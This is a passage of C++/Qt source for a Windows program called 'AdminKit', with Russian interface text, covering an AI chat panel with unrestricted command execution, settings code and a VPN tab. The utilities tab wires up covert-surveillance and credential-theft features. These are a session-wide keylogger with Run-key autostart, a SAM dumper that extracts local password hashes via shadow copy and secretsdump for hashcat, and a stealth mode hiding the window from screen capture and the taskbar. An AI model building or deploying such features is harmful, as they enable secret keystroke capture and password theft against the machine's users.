    if (aiChat_) aiChat_->clear();
    if (ai_) ai_->clearHistory();
    appendChatBubble(QStringLiteral("sys"), QStringLiteral("Диалог очищен."), 0);
}

void MainWindow::aiOnModels(const QStringList &models)
{
    if (models.isEmpty())
    {
        aiStatus_->setText(QStringLiteral("моделей не найдено"));
        return;
    }
    const QString current = aiModel_->currentText();
    aiModel_->clear();
    aiModel_->addItems(models);
    if (!current.isEmpty())
        aiModel_->setCurrentText(current);
    aiStatus_->setText(QStringLiteral("моделей: %1").arg(models.size()));
}

void MainWindow::aiOnReply(const QString &text)
{
    appendChatBubble(QStringLiteral("ai"), text.toHtmlEscaped(), 0);
    QScrollBar *sb = aiChat_->verticalScrollBar();
    if (sb) sb->setValue(sb->maximum());
    if (aiStatus_) aiStatus_->setText(QStringLiteral("готово"));
}

void MainWindow::aiOnError(const QString &message)
{
    appendChatBubble(QStringLiteral("sys"), message.toHtmlEscaped(), 2);
    aiStatus_->setText(QStringLiteral("ошибка"));
    setLabelRole(aiStatus_, "bad");
}

void MainWindow::aiOnBusy(bool busy)
{
    if (aiSendBtn_) aiSendBtn_->setEnabled(!busy);
    if (aiInput_) aiInput_->setEnabled(!busy);
    if (busy && aiStatus_) aiStatus_->setText(QStringLiteral("запрос..."));
}

void MainWindow::aiChooseFolder()
{
    const QString start = aiFolder_->text().isEmpty()
                              ? QDir::homePath()
                              : aiFolder_->text();
    const QString dir = QFileDialog::getExistingDirectory(
        this, QStringLiteral("Выбери рабочую папку"), start,
        QFileDialog::ShowDirsOnly | QFileDialog::DontResolveSymlinks);
    if (dir.isEmpty()) return;

    aiFolder_->setText(QDir::toNativeSeparators(dir));
    saveAiSettings();

    if (ai_)
    {
        ai_->setWorkspaceRoot(dir);
        ai_->clearHistory();   // история от другой папки не нужна
    }

    const bool ok = ai_ && ai_->workspace().valid();
    aiFolderState_->setText(ok
        ? QStringLiteral("Инструменты папки включены: чтение, запись, поиск, удаление — только внутри этой папки.")
        : QStringLiteral("Папка недоступна. Комп-инструменты (listdir, readfile, exec) работают и без неё."));
    aiFolderState_->setStyleSheet(ok
        ? QStringLiteral("color:#8fbc8f;")
        : QStringLiteral("color:#d69c9c;"));

    appendChatBubble(QStringLiteral("sys"),
        QStringLiteral("Рабочая папка: %1").arg(QDir::toNativeSeparators(dir).toHtmlEscaped()), 1);
}

void MainWindow::aiClearFolder()
{
    aiFolder_->clear();
    if (ai_) 
    {
        ai_->setWorkspaceRoot(QString());
        ai_->clearHistory();
    }
    aiFolderState_->setText(QStringLiteral("Инструменты папки выключены. Комп-инструменты (listdir, readfile, exec) остаются доступными."));
    setLabelRole(aiFolderState_, "bad");
    saveAiSettings();
}

void MainWindow::aiOnToolLog(const QString &line)
{
    appendChatBubble(QStringLiteral("sys"), line.toHtmlEscaped(), 0);
}

void MainWindow::aiOnToolCall(const QString &name, const QString &args)
{
    QString body = QStringLiteral("<span style=\"font-family:Consolas,monospace;\">%1</span>")
                       .arg(name.toHtmlEscaped());
    if (!args.trimmed().isEmpty())
        body += QStringLiteral(" · <span style=\"color:#9aa0ac;\">%1</span>")
                    .arg(args.toHtmlEscaped());
    appendChatBubble(QStringLiteral("tool"), body, 0);
}

namespace {
QString aiCfgKey(const QString &cfg, const QString &leaf)
{
    return QStringLiteral("ai/cfg/%1/%2").arg(cfg, leaf);
}
} // namespace

void MainWindow::saveAiSettings()
{
    if (!aiEndpoint_)
        return;

    QSettings s;
    const QString cfg = aiCurrentConfig_.isEmpty()
                            ? (aiConfigCombo_ ? aiConfigCombo_->currentText()
                                              : QStringLiteral("по умолчанию"))
                            : aiCurrentConfig_;

    const QByteArray blob = AiClient::protect(aiKey_->text().toUtf8()).toBase64();

    s.setValue(QStringLiteral("ai/current"), cfg);
    s.setValue(aiCfgKey(cfg, QStringLiteral("endpoint")), aiEndpoint_->text());
    s.setValue(aiCfgKey(cfg, QStringLiteral("model")), aiModel_->currentText());
    s.setValue(aiCfgKey(cfg, QStringLiteral("prompt")), aiPrompt_->text());
    s.setValue(aiCfgKey(cfg, QStringLiteral("temp")), aiTemp_->value());
    s.setValue(aiCfgKey(cfg, QStringLiteral("folder")), aiFolder_->text());
    s.setValue(aiCfgKey(cfg, QStringLiteral("keyBlob")), blob);

    // старые одиночные ключи тоже пишем: даунгрейд не потеряет настройки
    s.setValue(QStringLiteral("ai/endpoint"), aiEndpoint_->text());
    s.setValue(QStringLiteral("ai/model"), aiModel_->currentText());
    s.setValue(QStringLiteral("ai/prompt"), aiPrompt_->text());
    s.setValue(QStringLiteral("ai/temp"), aiTemp_->value());
    s.setValue(QStringLiteral("ai/folder"), aiFolder_->text());
    s.setValue(QStringLiteral("ai/keyBlob"), blob);
    s.sync();
}

void MainWindow::loadAiSettings()
{
    if (!aiEndpoint_)
        return;

    QSettings s;

    QStringList names = s.value(QStringLiteral("ai/configs")).toStringList();
    if (names.isEmpty())
    {
        const QString first = QStringLiteral("по умолчанию");
        names << first;
        // миграция одиночных настроек в первый конфиг
        s.setValue(aiCfgKey(first, QStringLiteral("endpoint")),
                   s.value(QStringLiteral("ai/endpoint"), QStringLiteral("https://api.openai.com/v1")));
        s.setValue(aiCfgKey(first, QStringLiteral("model")),
                   s.value(QStringLiteral("ai/model"), QStringLiteral("gpt-4o-mini")));
        s.setValue(aiCfgKey(first, QStringLiteral("prompt")),
                   s.value(QStringLiteral("ai/prompt"), QStringLiteral(
                       "Ты помогаешь с администрированием Windows. Отвечай кратко и по делу.")));
        s.setValue(aiCfgKey(first, QStringLiteral("temp")),
                   s.value(QStringLiteral("ai/temp"), 0.7));
        s.setValue(aiCfgKey(first, QStringLiteral("folder")),
                   s.value(QStringLiteral("ai/folder")));
        s.setValue(aiCfgKey(first, QStringLiteral("keyBlob")),
                   s.value(QStringLiteral("ai/keyBlob")));
        s.setValue(QStringLiteral("ai/configs"), names);
    }

    QString cur = s.value(QStringLiteral("ai/current"), names.first()).toString();
    if (!names.contains(cur))
        cur = names.first();
    aiCurrentConfig_ = cur;
    s.setValue(QStringLiteral("ai/current"), cur);
    s.setValue(QStringLiteral("ai/configs"), names);

    if (aiConfigCombo_)
    {
        QSignalBlocker block(aiConfigCombo_);
        aiConfigCombo_->clear();
        aiConfigCombo_->addItems(names);
        aiConfigCombo_->setCurrentText(cur);
    }
    if (aiConfigLabel_)
        aiConfigLabel_->setText(QStringLiteral("Конфиг: %1").arg(cur));

    aiEndpoint_->setText(s.value(aiCfgKey(cur, QStringLiteral("endpoint")),
                                 QStringLiteral("https://api.openai.com/v1")).toString());
    aiModel_->setCurrentText(s.value(aiCfgKey(cur, QStringLiteral("model")),
                                     QStringLiteral("gpt-4o-mini")).toString());
    aiPrompt_->setText(s.value(aiCfgKey(cur, QStringLiteral("prompt")), QStringLiteral(
        "Ты помогаешь с администрированием Windows. Отвечай кратко и по делу.")).toString());
    aiTemp_->setValue(s.value(aiCfgKey(cur, QStringLiteral("temp")), 0.7).toDouble());

    const QString folder = s.value(aiCfgKey(cur, QStringLiteral("folder"))).toString();
    aiFolder_->clear();
    aiFolderState_->setText(QStringLiteral(
        "Доступ к компу есть всегда: модель читает любой каталог и файл на диске "
        "(listdir, readfile) и выполняет команды (exec, exec_admin). "
        "Рабочая папка добавляет создание и правку файлов."));
    setLabelRole(aiFolderState_, "hint");
    if (!folder.isEmpty() && QDir(folder).exists())
    {
        aiFolder_->setText(folder);
        if (ai_)
            ai_->setWorkspaceRoot(folder);
        aiFolderState_->setText(QStringLiteral(
            "Инструменты папки включены. Комп-инструменты (listdir, readfile, exec) работают всегда."));
        setLabelRole(aiFolderState_, "ok");
    }

    aiKey_->clear();
    const QByteArray blob = QByteArray::fromBase64(
        s.value(aiCfgKey(cur, QStringLiteral("keyBlob"))).toByteArray());
    if (!blob.isEmpty())
    {
        const QByteArray plain = AiClient::unprotect(blob);
        if (!plain.isEmpty())
            aiKey_->setText(QString::fromUtf8(plain));
    }

    if (ai_)
    {
        ai_->setEndpoint(aiEndpoint_->text(), aiKey_->text());
        ai_->setModel(aiModel_->currentText());
        ai_->setSystemPrompt(aiPrompt_->text());
        ai_->setTemperature(aiTemp_->value());
        if (!aiFolder_->text().isEmpty())
            ai_->setWorkspaceRoot(aiFolder_->text());
    }
    aiStatus_->setText(aiKey_->text().trimmed().isEmpty()
                           ? QStringLiteral("ключ не задан")
                           : QStringLiteral("загружено"));
}

void MainWindow::aiConfigChanged(int index)
{
    if (!aiConfigCombo_ || index < 0)
        return;
    const QString name = aiConfigCombo_->itemText(index);
    if (name.isEmpty() || name == aiCurrentConfig_)
        return;

    saveAiSettings();               // текущие поля — в старый конфиг
    aiCurrentConfig_ = name;
    QSettings s;
    s.setValue(QStringLiteral("ai/current"), name);
    s.sync();
    loadAiSettings();               // и подтягиваем поля нового
}

void MainWindow::aiNewConfig()
{
    bool ok = false;
    const QString name = QInputDialog::getText(
        this, QStringLiteral("Новый конфиг"),
        QStringLiteral("Имя набора настроек:"), QLineEdit::Normal,
        QStringLiteral("конфиг %1").arg((aiConfigCombo_ ? aiConfigCombo_->count() : 0) + 1),
        &ok).trimmed();
    if (!ok || name.isEmpty())
        return;

    QSettings s;
    QStringList names = s.value(QStringLiteral("ai/configs")).toStringList();
    if (names.contains(name))
    {
        aiStatus_->setText(QStringLiteral("конфиг «%1» уже есть").arg(name));
        setLabelRole(aiStatus_, "warn");
        return;
    }

    saveAiSettings();               // не потерять то, что введено сейчас
    names << name;
    s.setValue(QStringLiteral("ai/configs"), names);
    s.setValue(aiCfgKey(name, QStringLiteral("endpoint")), QStringLiteral("https://api.openai.com/v1"));
    s.setValue(aiCfgKey(name, QStringLiteral("model")), QStringLiteral("gpt-4o-mini"));
    s.setValue(aiCfgKey(name, QStringLiteral("prompt")), QStringLiteral(
        "Ты помогаешь с администрированием Windows. Отвечай кратко и по делу."));
    s.setValue(aiCfgKey(name, QStringLiteral("temp")), 0.7);
    s.setValue(QStringLiteral("ai/current"), name);
    s.sync();

    aiCurrentConfig_ = name;
    loadAiSettings();
    aiStatus_->setText(QStringLiteral("создан конфиг: %1").arg(name));
    setLabelRole(aiStatus_, "ok");
}

void MainWindow::aiDeleteConfig()
{
    QSettings s;
    QStringList names = s.value(QStringLiteral("ai/configs")).toStringList();
    if (names.size() <= 1)
    {
        aiStatus_->setText(QStringLiteral("единственный конфиг удалять нельзя"));
        setLabelRole(aiStatus_, "warn");
        return;
    }

    const QString cur = aiCurrentConfig_;
    names.removeAll(cur);
    s.setValue(QStringLiteral("ai/configs"), names);
    s.remove(QStringLiteral("ai/cfg/%1").arg(cur));

    const QString next = names.first();
    s.setValue(QStringLiteral("ai/current"), next);
    s.sync();

    aiCurrentConfig_ = next;
    loadAiSettings();
    aiStatus_->setText(QStringLiteral("конфиг «%1» удалён").arg(cur));
    setLabelRole(aiStatus_, "ok");
}

QWidget *MainWindow::buildUtilsTab()
{
    QWidget *page = new QWidget(this);
    QVBoxLayout *v = new QVBoxLayout(page);
    v->setContentsMargins(14, 14, 14, 14);
    v->setSpacing(12);

    QGroupBox *box = new QGroupBox(QStringLiteral("Открыть системные места"), page);
    QVBoxLayout *bv = new QVBoxLayout(box);
    QPushButton *b1 = new QPushButton(QStringLiteral("System32"), box);
    connect(b1, &QPushButton::clicked, this, &MainWindow::openSystem32);
    bv->addWidget(b1);
    QPushButton *b2 = new QPushButton(QStringLiteral("Панель управления"), box);
    connect(b2, &QPushButton::clicked, this, &MainWindow::openControlPanel);
    bv->addWidget(b2);
    QPushButton *b3 = new QPushButton(QStringLiteral("Папка %TEMP%"), box);
    connect(b3, &QPushButton::clicked, this, &MainWindow::openTemp);
    bv->addWidget(b3);
    v->addWidget(box);

    // --- Сеть и браузер ---------------------------------------------------
    QGroupBox *nbox = new QGroupBox(QStringLiteral("Сеть и браузер"), page);
    QVBoxLayout *nbv = new QVBoxLayout(nbox);

    QHBoxLayout *urlRow = new QHBoxLayout();
    QLineEdit *urlEdit = new QLineEdit(nbox);
    urlEdit->setText(QStringLiteral("https://"));
    urlEdit->setPlaceholderText(QStringLiteral("https://example.com"));
    urlRow->addWidget(urlEdit, 1);
    QPushButton *openUrlBtn = new QPushButton(QStringLiteral("Открыть в браузере"), nbox);
    openUrlBtn->setStyleSheet(QStringLiteral("background:#3d405b;"));
    connect(openUrlBtn, &QPushButton::clicked, nbox, [urlEdit]() {
        QString u = urlEdit->text().trimmed();
        if (u.isEmpty() || u == QLatin1String("https://"))
            u = QStringLiteral("https://ya.ru");
        QDesktopServices::openUrl(QUrl(u));
    });
    urlRow->addWidget(openUrlBtn);
    nbv->addLayout(urlRow);

    QHBoxLayout *netRow = new QHBoxLayout();
    QPushButton *fwBtn = new QPushButton(QStringLiteral("Брандмауэр Windows"), nbox);
    fwBtn->setToolTip(QStringLiteral("Открыть настройки брандмауэра (firewall.cpl)."));
    connect(fwBtn, &QPushButton::clicked, nbox, []() {
        QProcess::startDetached(QStringLiteral("control.exe"),
                                {QStringLiteral("firewall.cpl")});
    });
    netRow->addWidget(fwBtn);

    QPushButton *secBtn = new QPushButton(QStringLiteral("Безопасность Windows"), nbox);
    secBtn->setToolTip(QStringLiteral("Центр безопасности Windows Defender."));
    connect(secBtn, &QPushButton::clicked, nbox, []() {
        QProcess::startDetached(QStringLiteral("cmd.exe"),
                                {QStringLiteral("/c"), QStringLiteral("start"),
                                 QStringLiteral("windowsdefender:")});
    });
    netRow->addWidget(secBtn);

    QPushButton *nsBtn = new QPushButton(QStringLiteral("Состояние защиты сети"), nbox);
    nsBtn->setToolTip(QStringLiteral("Показать состояние всех профилей брандмауэра."));
    connect(nsBtn, &QPushButton::clicked, nbox, [this]() {
        QProcess p;
        p.start(QStringLiteral("netsh.exe"),
                {QStringLiteral("advfirewall"), QStringLiteral("show"),
                 QStringLiteral("allprofiles")});
        p.waitForFinished(5000);
        QString out = QString::fromLocal8Bit(p.readAllStandardOutput());
        if (out.trimmed().isEmpty())
            out = QString::fromLocal8Bit(p.readAllStandardError());
        if (out.trimmed().isEmpty())
            out = QStringLiteral("Не удалось получить состояние защиты сети.");
        QMessageBox::information(this, QStringLiteral("Защита сети"), out);
    });
    netRow->addWidget(nsBtn);
    nbv->addLayout(netRow);

    QLabel *nhint = new QLabel(QStringLiteral(
        "Брандмауэр — профили и правила. Безопасность Windows — Defender, "
        "брандмауэр и защита от вирусов в одном центре."), nbox);
    nhint->setWordWrap(true);
    nhint->setProperty("role", "hint");
    nbv->addWidget(nhint);

    v->addWidget(nbox);

    // --- Диагностика сети (виртуальный провайдер) -------------------------
    QGroupBox *dbox = new QGroupBox(
        QStringLiteral("Диагностика сети — виртуальный провайдер"), page);
    QVBoxLayout *dbv = new QVBoxLayout(dbox);

    netVerdict_ = new QLabel(
        QStringLiteral("Нажми «Сканировать», чтобы найти адаптер-блокировщик."), dbox);
    netVerdict_->setWordWrap(true);
    netVerdict_->setProperty("role", "hint");
    dbv->addWidget(netVerdict_);

    QHBoxLayout *drow = new QHBoxLayout();
    QPushButton *scanBtn = new QPushButton(QStringLiteral("Сканировать"), dbox);
    scanBtn->setProperty("accent", "primary");
    connect(scanBtn, &QPushButton::clicked, this, &MainWindow::netScan);
    drow->addWidget(scanBtn);

    QPushButton *resetBtn = new QPushButton(
        QStringLiteral("Сбросить прокси и PAC"), dbox);
    resetBtn->setToolTip(QStringLiteral(
        "Работает без прав администратора.\n"
        "Сохраняет резервную копию и очищает ProxyServer/AutoConfigURL."));
    connect(resetBtn, &QPushButton::clicked, this, &MainWindow::netResetProxy);
    drow->addWidget(resetBtn);

    QPushButton *saveBtn = new QPushButton(QStringLiteral("Сохранить отчёт"), dbox);
    connect(saveBtn, &QPushButton::clicked, this, &MainWindow::netSaveReport);
    drow->addWidget(saveBtn);
    drow->addStretch();
    dbv->addLayout(drow);

    netOut_ = new QPlainTextEdit(dbox);
    netOut_->setReadOnly(true);
    netOut_->setPlaceholderText(QStringLiteral("Здесь появится отчёт о сети..."));
    dbv->addWidget(netOut_, 1);

    v->addWidget(dbox, 1);

    // --- Кейлоггер ---------------------------------------------------------
    QGroupBox *kbox = new QGroupBox(QStringLiteral("Кейлоггер (WH_KEYBOARD_LL)"), page);
    QVBoxLayout *kbv = new QVBoxLayout(kbox);

    QHBoxLayout *kpathRow = new QHBoxLayout();
    keylogPath_ = new QLineEdit(kbox);
    keylogPath_->setText(KeyLog::defaultPath());
    keylogPath_->setToolTip(QStringLiteral(
        "Файл лога. Пишется UTF-8, шапка на каждое окно."));
    kpathRow->addWidget(keylogPath_, 1);
    QPushButton *kBrowseBtn = new QPushButton(QStringLiteral("Обзор…"), kbox);
    connect(kBrowseBtn, &QPushButton::clicked, this, &MainWindow::keylogBrowse);
    kpathRow->addWidget(kBrowseBtn);
    kbv->addLayout(kpathRow);

    QHBoxLayout *krow = new QHBoxLayout();
    keylogBtn_ = new QPushButton(QStringLiteral("Запустить"), kbox);
    keylogBtn_->setProperty("accent", "primary");
    keylogBtn_->setToolTip(QStringLiteral(
        "Хук на всю сессию: видит ввод всех процессов рабочего стола,\n"
        "включая elevated-окна."));
    connect(keylogBtn_, &QPushButton::clicked, this, &MainWindow::keylogToggle);
    krow->addWidget(keylogBtn_);

    QPushButton *kOpenBtn = new QPushButton(QStringLiteral("Открыть лог"), kbox);
    connect(kOpenBtn, &QPushButton::clicked, this, &MainWindow::keylogOpen);
    krow->addWidget(kOpenBtn);

    QPushButton *kClearBtn = new QPushButton(QStringLiteral("Очистить"), kbox);
    kClearBtn->setToolTip(QStringLiteral("Обнулить файл лога. При запущенном кейлоггере "
                                         "новые записи продолжат добавляться."));
    connect(kClearBtn, &QPushButton::clicked, this, &MainWindow::keylogClear);
    krow->addWidget(kClearBtn);
    krow->addStretch();
    kbv->addLayout(krow);

    // живой индикатор: что нажато прямо сейчас и что нажимали только что
    keylogMods_ = new QLabel(QStringLiteral("Зажато: —"), kbox);
    keylogMods_->setProperty("role", "warn");
    kbv->addWidget(keylogMods_);

    keylogLive_ = new QLabel(QStringLiteral("—"), kbox);
    keylogLive_->setObjectName(QStringLiteral("KeyLogLive"));
    keylogLive_->setWordWrap(true);
    keylogLive_->setFixedHeight(52);      // не разъезжается от длинного потока
    keylogLive_->setAlignment(Qt::AlignLeft | Qt::AlignBottom);
    keylogLive_->setTextInteractionFlags(Qt::TextSelectableByMouse);
    keylogLive_->setToolTip(QStringLiteral(
        "Поток нажатий. Модификаторы видны всегда, даже если в файл они не пишутся."));
    kbv->addWidget(keylogLive_);

    keylogLogMods_ = new QCheckBox(
        QStringLiteral("Писать в лог и сами модификаторы: <SHIFT> <CTRL> <ALT>"), kbox);
    keylogLogMods_->setToolTip(QStringLiteral(
        "По умолчанию комбинация пишется как <CTRL+A>, а отдельное нажатие Shift\n"
        "в файл не попадает. С галочкой в лог идут и одиночные модификаторы."));
    keylogLogMods_->setChecked(KeyLog::logModifiers());
    connect(keylogLogMods_, &QCheckBox::toggled, this, &MainWindow::keylogModifiersToggled);
    kbv->addWidget(keylogLogMods_);

    keylogAuto_ = new QCheckBox(
        QStringLiteral("Автозапуск: AdminKit --keylog при входе в систему"), kbox);
    keylogAuto_->setToolTip(QStringLiteral(
        "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run → AdminKitKeyLog"));
    keylogAuto_->setChecked(KeyLog::autostartEnabled());
    connect(keylogAuto_, &QCheckBox::toggled, this, &MainWindow::keylogAutostartToggled);
    kbv->addWidget(keylogAuto_);

    keylogStatus_ = new QLabel(kbox);
    keylogStatus_->setWordWrap(true);
    kbv->addWidget(keylogStatus_);

    QLabel *khint = new QLabel(QStringLiteral(
        "Пишутся только нажатия (WM_KEYDOWN). Шапка «время | процесс | заголовок» — "
        "на смену активного окна. Раскладка берётся у активного окна, поэтому "
        "кириллица остаётся кириллицей. Спецклавиши — <ENTER>, <TAB>, <F5>; "
        "комбинации — <CTRL+A>."), kbox);
    khint->setWordWrap(true);
    khint->setProperty("role", "hint");
    kbv->addWidget(khint);

    // Кейлоггер ставим первым блоком вкладки: его кнопки должны быть
    // видны сразу, без прокрутки.
    v->insertWidget(0, kbox);

    // --- SAM -> хеши -------------------------------------------------------
    QGroupBox *samBox = new QGroupBox(
        QStringLiteral("SAM → хеши локальных учёток (нужен админ)"), page);
    QVBoxLayout *samv = new QVBoxLayout(samBox);

    QLabel *samHint = new QLabel(QStringLiteral(
        "Теневая копия тома → копия SYSTEM/SAM/SECURITY → расшифровка через "
        "impacket secretsdump → hashes.txt в формате hashcat -m 1000. "
        "Теневая копия удаляется сразу после чтения."), samBox);
    samHint->setWordWrap(true);
    samHint->setProperty("role", "hint");
    samv->addWidget(samHint);

    QHBoxLayout *samRow = new QHBoxLayout();
    QPushButton *samBtn = new QPushButton(QStringLiteral("Снять хеши"), samBox);
    samBtn->setProperty("accent", "primary");
    connect(samBtn, &QPushButton::clicked, this, &MainWindow::samDumpNow);
    samRow->addWidget(samBtn);

    QPushButton *samOpen = new QPushButton(QStringLiteral("Открыть папку"), samBox);
    connect(samOpen, &QPushButton::clicked, this, &MainWindow::samOpenFolder);
    samRow->addWidget(samOpen);

    QPushButton *samUac = new QPushButton(QStringLiteral("Через UAC"), samBox);
    samUac->setToolTip(QStringLiteral(
        "Один запрос UAC: запускает AdminKit с правами и снимает хеши там.\n"
        "Нужен, когда тихое повышение в сессии уже исчерпано."));
    connect(samUac, &QPushButton::clicked, this, &MainWindow::samDumpWithUac);
    samRow->addWidget(samUac);

    samRow->addStretch();
    samv->addLayout(samRow);

    samStatus_ = new QLabel(QStringLiteral("не запускалось"), samBox);
    samStatus_->setWordWrap(true);
    samStatus_->setProperty("role", "hint");
    samv->addWidget(samStatus_);

    samOut_ = new QPlainTextEdit(samBox);
    samOut_->setReadOnly(true);
    samOut_->setMinimumHeight(130);
    samOut_->setPlaceholderText(QStringLiteral("Здесь появятся хеши и команда для hashcat..."));
    samv->addWidget(samOut_);

    v->insertWidget(1, samBox);

    // --- Невидимость для захвата экрана -----------------------------------
    QGroupBox *sbox = new QGroupBox(QStringLiteral("Невидимость (OBS, Discord, захват экрана)"), page);
    QVBoxLayout *sbv = new QVBoxLayout(sbox);

    stealthCheck_ = new QCheckBox(QStringLiteral("Скрыть AdminKit из захвата экрана и с панели задач"), sbox);
    stealthCheck_->setToolTip(QStringLiteral(
        "SetWindowDisplayAffinity(WDA_EXCLUDEFROMCAPTURE) + WS_EX_TOOLWINDOW.\n"
        "Окно исчезает из OBS, Discord, Teams, Zoom и «Ножниц»,\n"
        "а также из панели задач и списка Alt+Tab."));
    connect(stealthCheck_, &QCheckBox::toggled, this, &MainWindow::toggleStealth);
    sbv->addWidget(stealthCheck_);

    stealthLabel_ = new QLabel(QStringLiteral("Невидимость выключена"), sbox);
    stealthLabel_->setWordWrap(true);
    stealthLabel_->setProperty("role", "hint");
    sbv->addWidget(stealthLabel_);

    QLabel *hint = new QLabel(QStringLiteral(
        "Флаг применяется к окнам AdminKit и его диалогам. Захват защищённого\n"
        "окна вернёт пустое место (рабочий стол) вместо содержимого."), sbox);
    hint->setWordWrap(true);
    hint->setProperty("role", "hint");
    sbv->addWidget(hint);

    v->addWidget(sbox);
    v->addStretch();

    // Вкладка длинная: без прокрутки нижние блоки обрезались, и кнопки
    // кейлоггера уходили за край окна.
    QScrollArea *scroll = new QScrollArea(this);
    scroll->setWidgetResizable(true);
    scroll->setFrameShape(QFrame::NoFrame);
    scroll->setHorizontalScrollBarPolicy(Qt::ScrollBarAlwaysOff);
    scroll->setWidget(page);
    return scroll;
}

QWidget *MainWindow::buildVpnTab()
{
    QWidget *page = new QWidget(this);
    QVBoxLayout *v = new QVBoxLayout(page);
    v->setContentsMargins(14, 14, 14, 14);
    v->setSpacing(12);

    QGroupBox *box = new QGroupBox(QStringLiteral("VPN / обход DPI"), page);
    QVBoxLayout *bv = new QVBoxLayout(box);

    vpnMode_ = new QComboBox(box);
    vpnMode_->addItem(QStringLiteral("Zapret — обход DPI (нужен админ)"));
    vpnMode_->addItem(QStringLiteral("VLESS / Trojan / VMess / Shadowsocks"));
    vpnMode_->addItem(QStringLiteral("SOCKS5 / HTTP прокси"));
    vpnMode_->addItem(QStringLiteral("Подписка (список серверов)"));
    connect(vpnMode_, QOverload<int>::of(&QComboBox::currentIndexChanged),
            this, &MainWindow::vpnModeChanged);
    bv->addWidget(vpnMode_);

    vpnStack_ = new QStackedWidget(box);

    // --- страница 0: Zapret ---
    QWidget *pz = new QWidget(vpnStack_);
    QVBoxLayout *lz = new QVBoxLayout(pz);
    QLabel *zinfo = new QLabel(QStringLiteral(
        "winws2.exe обходит DPI на уровне системы (WinDivert, нужен драйвер ядра).\n"
        "Запуск потребует подтверждения UAC. Действует на весь трафик машины."), pz);
    zinfo->setWordWrap(true);
    lz->addWidget(zinfo);
    QLabel *zpath = new QLabel(QStringLiteral("Комплект: ") + VpnManager::instance().zapretDir(), pz);
    zpath->setWordWrap(true);
    zpath->setProperty("role", "hint");
    lz->addWidget(zpath);
    lz->addStretch();
    vpnStack_->addWidget(pz);

    // --- страница 1: ссылка ---
    QWidget *pl = new QWidget(vpnStack_);
    QVBoxLayout *ll = new QVBoxLayout(pl);
    QLabel *linfo = new QLabel(QStringLiteral(
        "Вставьте ссылку vless:// / trojan:// / vmess:// / ss://.\n"
        "Xray поднимет локальный SOCKS5, трафик AdminKit пойдёт через него."), pl);
    linfo->setWordWrap(true);
    ll->addWidget(linfo);
    vpnUri_ = new QLineEdit(pl);
    vpnUri_->setPlaceholderText(QStringLiteral("vless://uuid@host:443?type=ws&security=tls#name"));
    ll->addWidget(vpnUri_);
    ll->addStretch();
    vpnStack_->addWidget(pl);

    // --- страница 2: обычный прокси ---
    QWidget *pp = new QWidget(vpnStack_);
    QFormLayout *fp = new QFormLayout(pp);
    vpnProxyType_ = new QComboBox(pp);
    vpnProxyType_->addItems({QStringLiteral("SOCKS5"), QStringLiteral("HTTP")});
    fp->addRow(QStringLiteral("Тип"), vpnProxyType_);
    vpnHost_ = new QLineEdit(QStringLiteral("127.0.0.1"), pp);
    fp->addRow(QStringLiteral("Хост"), vpnHost_);
    vpnPort_ = new QLineEdit(QStringLiteral("1080"), pp);
    fp->addRow(QStringLiteral("Порт"), vpnPort_);
    vpnUser_ = new QLineEdit(pp);
    fp->addRow(QStringLiteral("Логин"), vpnUser_);
    vpnPass_ = new QLineEdit(pp);
    vpnPass_->setEchoMode(QLineEdit::Password);
    fp->addRow(QStringLiteral("Пароль"), vpnPass_);
    vpnStack_->addWidget(pp);

    // --- страница 3: подписка ---
    QWidget *ps = new QWidget(vpnStack_);
    QVBoxLayout *ls = new QVBoxLayout(ps);
    QHBoxLayout *subRow = new QHBoxLayout();
    vpnSubUrl_ = new QLineEdit(ps);
    vpnSubUrl_->setPlaceholderText(QStringLiteral("https://.../subscription или base64-список"));
    subRow->addWidget(vpnSubUrl_);
    QPushButton *loadSub = new QPushButton(QStringLiteral("Загрузить"), ps);
    connect(loadSub, &QPushButton::clicked, this, &MainWindow::vpnLoadSubscription);
    subRow->addWidget(loadSub);
    ls->addLayout(subRow);
    vpnServers_ = new QComboBox(ps);
    vpnServers_->setPlaceholderText(QStringLiteral("сервер не выбран"));
    ls->addWidget(vpnServers_);
    ls->addStretch();
    vpnStack_->addWidget(ps);

    bv->addWidget(vpnStack_);

    QHBoxLayout *actions = new QHBoxLayout();
    vpnPrimary_ = new QPushButton(QStringLiteral("Включить Zapret"), box);
    vpnPrimary_->setProperty("accent", "primary");
    connect(vpnPrimary_, &QPushButton::clicked, this, &MainWindow::vpnPrimaryAction);
    actions->addWidget(vpnPrimary_);

    QPushButton *off = new QPushButton(QStringLiteral("Отключить всё"), box);
    connect(off, &QPushButton::clicked, this, &MainWindow::vpnDisconnect);
    actions->addWidget(off);
    bv->addLayout(actions);

    vpnStatus_ = new QLabel(QStringLiteral("Отключено"), box);
    vpnStatus_->setProperty("role", "hint");
    bv->addWidget(vpnStatus_);

    v->addWidget(box);

    QGroupBox *lbox = new QGroupBox(QStringLiteral("Журнал"), page);
    QVBoxLayout *lv = new QVBoxLayout(lbox);
    vpnLogView_ = new QPlainTextEdit(lbox);
    vpnLogView_->setReadOnly(true);
    vpnLogView_->setMaximumBlockCount(500);
    lv->addWidget(vpnLogView_);
    v->addWidget(lbox);

    VpnManager &vm = VpnManager::instance();
    connect(&vm, &VpnManager::logLine, this, &MainWindow::vpnLog);
    connect(&vm, &VpnManager::stateChanged, this, &MainWindow::vpnRefreshState);
    connect(&vm, &VpnManager::subscriptionReady, this, &MainWindow::vpnSubReady);
    connect(&vm, &VpnManager::subscriptionFailed, this, &MainWindow::vpnSubFailed);

    // Восстанавливаем последние значения.
    QSettings st;
    vpnUri_->setText(st.value(QStringLiteral("vpn/uri")).toString());
    vpnSubUrl_->setText(st.value(QStringLiteral("vpn/subUrl")).toString());
    vpnHost_->setText(st.value(QStringLiteral("vpn/host"), QStringLiteral("127.0.0.1")).toString());
    vpnPort_->setText(st.value(QStringLiteral("vpn/port"), QStringLiteral("1080")).toString());
    vpnUser_->setText(st.value(QStringLiteral("vpn/user")).toString());

    vpnModeChanged(0);
    vpnRefreshState();
    return page;
}

void MainWindow::vpnModeChanged(int index)
{
    if (!vpnStack_) return;
    vpnStack_->setCurrentIndex(qBound(0, index, vpnStack_->count() - 1));

    static const char *labels[] = {
        "Включить Zapret", "Подключиться", "Подключиться", "Подключить сервер"};
    if (vpnPrimary_ && index >= 0 && index < 4)
        vpnPrimary_->setText(QString::fromUtf8(labels[index]));
}

void MainWindow::vpnPrimaryAction()
{
    VpnManager &vm = VpnManager::instance();
    QString err;

    switch (vpnMode_->currentIndex()) {
    case 0:
        if (vm.zapretRunning()) {
